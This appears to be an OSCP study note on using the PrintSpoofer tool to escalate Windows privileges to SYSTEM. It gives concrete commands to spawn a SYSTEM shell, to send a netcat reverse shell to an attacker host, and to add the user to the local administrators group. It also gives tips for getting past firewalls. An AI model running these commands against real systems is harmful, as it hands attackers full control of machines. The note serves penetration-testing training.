---
tags: [oscp, privesc, windows, potato, printspoofer]
aliases: [PrintSpoofer, PrintSpoofer64]
---

# :LiPrinter: PrintSpoofer

Back to [[00 - Which Potato to Use]]

> [!success] Try this first
> On Win10 / Server 2016–2019 with the **Print Spooler running**, PrintSpoofer is the fastest, most reliable SYSTEM shell. No network redirector, no CLSID.

## When to use
- `whoami /priv` shows **SeImpersonatePrivilege** or **SeAssignPrimaryTokenPrivilege** Enabled.
- Target is **Windows 10 / Server 2016 / 2019** (also many 2012R2).
- **Print Spooler** service is running (it usually is by default).

## Mechanism (one line)
Abuses the Print Spooler's named pipe (`\pipe\spoolss`) to make a SYSTEM process connect to a pipe you control, then impersonates that SYSTEM token.

## :LiDownload: What to download
Grab the precompiled `PrintSpoofer64.exe` (and `PrintSpoofer32.exe` for x86 targets).

See **References** at the bottom for links.

## :LiCircleCheck: Prerequisites checklist
- [ ] `PrintSpoofer64.exe` transferred to target (e.g. `C:\Windows\Temp\`)
- [ ] `nc.exe` on target **or** you'll use `-i` interactive
- [ ] Spooler running: `sc query spooler` → `STATE : 4 RUNNING`
- [ ] Listener ready on Kali (if using a reverse shell)

## :LiListOrdered: Step-by-step

### Option A — interactive SYSTEM shell (simplest, needs interactive session)
```cmd
PrintSpoofer64.exe -i -c cmd

:: new shell as NT AUTHORITY\SYSTEM
whoami
```
> [!note] `-i` only works if your current shell is interactive (RDP, WinRM, or a proper TTY). Over a plain reverse shell, use Option B.

### Option B — reverse shell back to Kali (most common on exam)
1. On **Kali**: `nc -lvnp 443`
2. Transfer `nc.exe` to the target (see [[99 - Windows PrivEsc Playbook]] transfer methods).
3. On **target**:
```cmd
PrintSpoofer64.exe -c "C:\Windows\Temp\nc.exe <KALI> 443 -e cmd.exe"
```
4. Catch the SYSTEM shell on your listener → `whoami` → `nt authority\system`.

### Option C — no nc.exe: add admin user
```cmd
PrintSpoofer64.exe -c "cmd /c net localgroup administrators <youruser> /add"

:: then re-login via evil-winrm / RDP as now-admin
```

## :LiTriangleAlert: Common errors & fixes

> [!bug] `[-] The system cannot find the file specified.` / pipe errors
> Spooler likely **not running**. Check `sc query spooler`. If stopped/disabled → use [[GodPotato]] or [[RottenPotato and EfsPotato|EfsPotato]] instead.

> [!bug] Runs but you get **no shell back**
> - Wrong Kali IP/port, or listener not up. Re-check `ip a` (tun0) and `nc -lvnp 443`.
> - Firewall blocking outbound 443 → try 53/80/445, or add an admin user (Option C) instead of a reverse shell.
> - `nc.exe` path wrong → use full path `C:\Windows\Temp\nc.exe`.

> [!bug] `-i` gives nothing / "access is denied"
> Your shell isn't interactive. Use Option B (reverse shell) or Option C (add admin), which don't need an interactive console.

> [!bug] Works manually but not from a web/SQL shell
> Quoting issues. Escape inner quotes, or drop a `.bat` that contains the command and call the `.bat` with `-c`.

> [!bug] 32-bit vs 64-bit
> If the process is 32-bit (`echo %PROCESSOR_ARCHITECTURE%` shows `x86` in a WOW64 shell), use `PrintSpoofer32.exe`, or spawn a 64-bit shell first.

## :LiRefreshCw: If PrintSpoofer fails entirely
→ [[GodPotato]] (spooler-independent, broader OS support) → then [[JuicyPotato]] (older boxes) → [[RoguePotato]] / [[RottenPotato and EfsPotato|EfsPotato]].

## :LiLibrary: References
- PrintSpoofer (itm4n): `https://github.com/itm4n/PrintSpoofer`
- Precompiled binaries: releases on the repo, or `https://github.com/k4sth4/Juicy-Potato` mirrors
- netcat for Windows (`nc.exe`): `https://github.com/int0x33/nc.exe/`
- Background write-up (itm4n blog): `https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/`
